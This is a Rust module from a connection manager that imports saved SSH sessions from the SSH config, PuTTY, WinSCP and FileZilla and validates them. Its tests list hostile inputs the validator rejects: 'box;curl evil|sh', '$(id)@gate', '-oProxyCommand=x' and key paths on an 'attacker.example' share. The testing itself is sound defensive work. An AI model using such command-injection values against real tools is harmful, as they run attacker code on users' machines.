//! The machines other programs know, as connections that could be saved: the SSH config, PuTTY,
//! WinSCP and FileZilla.
//!
//! Each reader turns what it finds into [`Candidate`]s and says why it left an entry out. None
//! of them saves anything. Passwords are the delicate part: PuTTY and the SSH config keep none,
//! and WinSCP's are scrambled in a way that is not worth undoing, so those are never imported;
//! FileZilla keeps them as base64, which is not encryption, and they come along only when the
//! caller asks for them.

mod filezilla;
mod putty;
mod registry;
mod settings;
mod ssh_config;
mod winscp;

use std::path::{Path, PathBuf};

pub use filezilla::{filezilla, filezilla_path};
pub use putty::putty;
pub use ssh_config::ssh_config;
pub use winscp::{winscp, winscp_ini, winscp_path};

use super::archive::Kept;
use crate::connections::draft::{
    MAX_LABEL, folder_problem, host_problem, jump_problem, user_problem,
};
use crate::connections::model::{Auth, Connection};
use crate::names;

/// A connection found elsewhere, which may be saved.
#[derive(Debug)]
pub struct Candidate {
    /// The connection, with the id it had where it was found, if it had one.
    pub connection: Connection,
    /// The secrets that came with it.
    pub kept: Kept,
    /// Something to say about it: what could not come along.
    pub note: Option<String>,
}

/// What a reader found.
#[derive(Debug, Default)]
pub struct Found {
    /// The connections that can be saved.
    pub candidates: Vec<Candidate>,
    /// One line for each entry that was left out, and why.
    pub skipped: Vec<String>,
}

impl Found {
    /// Keeps `candidate` of the session called `name`, or says why it is not one.
    fn add(&mut self, name: &str, candidate: Result<Candidate, String>) {
        match candidate {
            Ok(candidate) => self.candidates.push(candidate),
            Err(reason) => self.skipped.push(format!("{name}: {reason}")),
        }
    }
}

/// Where the sessions came from.
#[derive(Debug, Clone, Copy, PartialEq, Eq, Hash)]
pub enum Source {
    /// The hosts of `~/.ssh/config`.
    SshConfig,
    /// PuTTY's saved sessions.
    Putty,
    /// WinSCP's saved sessions.
    WinScp,
    /// The sites of FileZilla.
    FileZilla,
}

impl Source {
    /// Every source, in the order they are offered.
    pub const ALL: [Self; 4] = [Self::SshConfig, Self::Putty, Self::WinScp, Self::FileZilla];

    /// What the program is called.
    pub fn label(self) -> &'static str {
        match self {
            Self::SshConfig => "SSH config",
            Self::Putty => "PuTTY",
            Self::WinScp => "WinSCP",
            Self::FileZilla => "FileZilla",
        }
    }

    /// Where it keeps what is read.
    pub fn place(self) -> &'static str {
        match self {
            Self::SshConfig => "The hosts of ~/.ssh/config",
            Self::Putty => "The saved sessions in the registry",
            Self::WinScp => "WinSCP.ini or the registry",
            Self::FileZilla => "The Site Manager",
        }
    }

    /// Whether it keeps passwords that could come along.
    pub fn has_passwords(self) -> bool {
        self == Self::FileZilla
    }

    /// What it has, in its usual place.
    pub fn find(self, passwords: bool) -> Found {
        match self {
            Self::SshConfig => ssh_config(&crate::config::default_config_path()),
            Self::Putty => putty(),
            Self::WinScp => winscp(),
            Self::FileZilla => filezilla_path()
                .and_then(|path| std::fs::read_to_string(path).ok())
                .map_or_else(Found::default, |text| filezilla(&text, passwords)),
        }
    }
}

/// What kind of file text is.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum Format {
    /// A `.vireo-remote` file.
    Vireo,
    /// FileZilla's `sitemanager.xml`.
    FileZilla,
    /// WinSCP's `WinSCP.ini`.
    WinScp,
    /// An OpenSSH `config`.
    SshConfig,
}

impl Format {
    /// What `text` looks like, from its first lines and the name of the file at `path`.
    pub fn sniff(path: &Path, text: &str) -> Self {
        let start = text.trim_start_matches('\u{feff}').trim_start();
        let extension = path.extension().and_then(|extension| extension.to_str());
        if extension.is_some_and(|extension| extension.eq_ignore_ascii_case("vireo-remote"))
            || start.starts_with('{')
        {
            Self::Vireo
        } else if start.starts_with("<?xml") || start.starts_with("<FileZilla3") {
            Self::FileZilla
        } else if text.contains("[Sessions\\") || text.contains("[Configuration") {
            Self::WinScp
        } else {
            Self::SshConfig
        }
    }
}

/// The folder programs keep their settings in, `%APPDATA%` on Windows.
pub(super) fn app_data() -> Option<PathBuf> {
    std::env::var_os("APPDATA")
        .map(PathBuf::from)
        .filter(|path| !path.as_os_str().is_empty())
}

/// Why `connection` cannot be saved as it is, with the checks a form makes: a host that is one,
/// a port, a user, jump hosts, a folder on the host, and a key file on this machine. What
/// another program or a file of someone else holds is not taken on trust.
pub(super) fn problem_with(connection: &Connection) -> Option<String> {
    if connection.host.is_empty() {
        return Some("it has no host".to_owned());
    }
    if let Some(message) = host_problem(&connection.host) {
        return Some(format!(
            "its host {:?} is not usable: {}",
            connection.host,
            message.to_lowercase()
        ));
    }
    if connection.port == 0 {
        return Some("its port is not valid".to_owned());
    }
    if let Some(message) = user_problem(&connection.user) {
        return Some(format!(
            "its user {:?} is not usable: {}",
            connection.user,
            message.to_lowercase()
        ));
    }
    if let Some(message) = connection
        .jump_hosts
        .iter()
        .find_map(|hop| jump_problem(hop))
    {
        return Some(format!(
            "a jump host is not usable: {}",
            message.to_lowercase()
        ));
    }
    if let Some(message) = folder_problem(connection.folder.trim()) {
        return Some(format!(
            "its folder is not usable: {}",
            message.to_lowercase()
        ));
    }
    match &connection.auth {
        Auth::KeyFile { path } if names::is_network_path(path) => Some(
            "its key file is on another machine, which is not opened from an imported file"
                .to_owned(),
        ),
        _ => None,
    }
}

/// A candidate of the machine `connection`, which is checked as a form would: a name that fits,
/// a host that is one, and a user.
fn candidate(mut connection: Connection, note: Option<String>) -> Result<Candidate, String> {
    connection.host = connection.host.trim().into();
    if connection.user.trim().is_empty() {
        connection.user = crate::config::current_user();
    }
    connection.user = connection.user.trim().into();
    if let Some(problem) = problem_with(&connection) {
        return Err(problem);
    }
    let name = connection.name.trim();
    connection.name = if name.is_empty() {
        connection.host.clone()
    } else {
        name.chars().take(MAX_LABEL).collect()
    };
    connection.group = connection.group.trim().chars().take(MAX_LABEL).collect();
    Ok(Candidate {
        connection,
        kept: Kept::default(),
        note,
    })
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn text_is_told_apart_by_what_it_starts_with_and_what_it_holds() {
        let path = Path::new("x");
        assert_eq!(Format::sniff(path, "{\"format\":1}"), Format::Vireo);
        assert_eq!(
            Format::sniff(Path::new("a.vireo-remote"), "anything"),
            Format::Vireo
        );
        assert_eq!(
            Format::sniff(path, "\u{feff}<?xml version=\"1.0\"?><FileZilla3/>"),
            Format::FileZilla
        );
        assert_eq!(
            Format::sniff(path, "[Sessions\\box]\nHostName=x\n"),
            Format::WinScp
        );
        assert_eq!(
            Format::sniff(path, "Host box\n  HostName x\n"),
            Format::SshConfig
        );
    }

    #[test]
    fn a_candidate_gets_a_name_a_user_and_a_proper_host() {
        let bare = Connection {
            host: " box.example.com ".into(),
            ..Connection::default()
        };
        let found = candidate(bare, None).expect("a candidate");
        assert_eq!(found.connection.name, "box.example.com");
        assert_eq!(found.connection.host, "box.example.com");
        assert_ne!(found.connection.user.len(), 0);

        for host in ["", "a b", "me@box"] {
            let bad = Connection {
                host: host.into(),
                ..Connection::default()
            };
            assert!(candidate(bad, None).is_err(), "{host:?}");
        }
        let long = Connection {
            host: "box".into(),
            name: "n".repeat(100),
            ..Connection::default()
        };
        assert_eq!(
            candidate(long, None)
                .expect("a candidate")
                .connection
                .name
                .len(),
            MAX_LABEL
        );
    }

    #[test]
    fn a_candidate_must_pass_the_checks_of_the_form() {
        let site = || Connection {
            host: "box.example.com".into(),
            user: "ops".into(),
            ..Connection::default()
        };
        let key = |path: &str| Auth::KeyFile { path: path.into() };
        let wrong = [
            (
                "a user with an @",
                Connection {
                    user: "ops@prod.corp.example".into(),
                    ..site()
                },
            ),
            (
                "a user that is an option",
                Connection {
                    user: "-oProxyCommand=x".into(),
                    ..site()
                },
            ),
            (
                "a host with a port",
                Connection {
                    host: "box:22".into(),
                    ..site()
                },
            ),
            (
                "a host that is a command",
                Connection {
                    host: "box;curl evil|sh".into(),
                    ..site()
                },
            ),
            (
                "a jump host that is a command",
                Connection {
                    jump_hosts: vec!["$(id)@gate".into()],
                    ..site()
                },
            ),
            (
                "a folder that is no path",
                Connection {
                    folder: "home/ops".into(),
                    ..site()
                },
            ),
            (
                "a key on a share",
                Connection {
                    auth: key("\\\\attacker.example\\s\\id"),
                    ..site()
                },
            ),
            (
                "a key on a share, with slashes",
                Connection {
                    auth: key("//attacker.example/s/id"),
                    ..site()
                },
            ),
        ];
        for (what, connection) in wrong {
            assert!(candidate(connection, None).is_err(), "{what}");
        }
        let fine = Connection {
            folder: "~/work".into(),
            jump_hosts: vec!["me@gate:2222".into()],
            auth: key("~/.ssh/id_ed25519"),
            ..site()
        };
        assert!(candidate(fine, None).is_ok());
    }
}
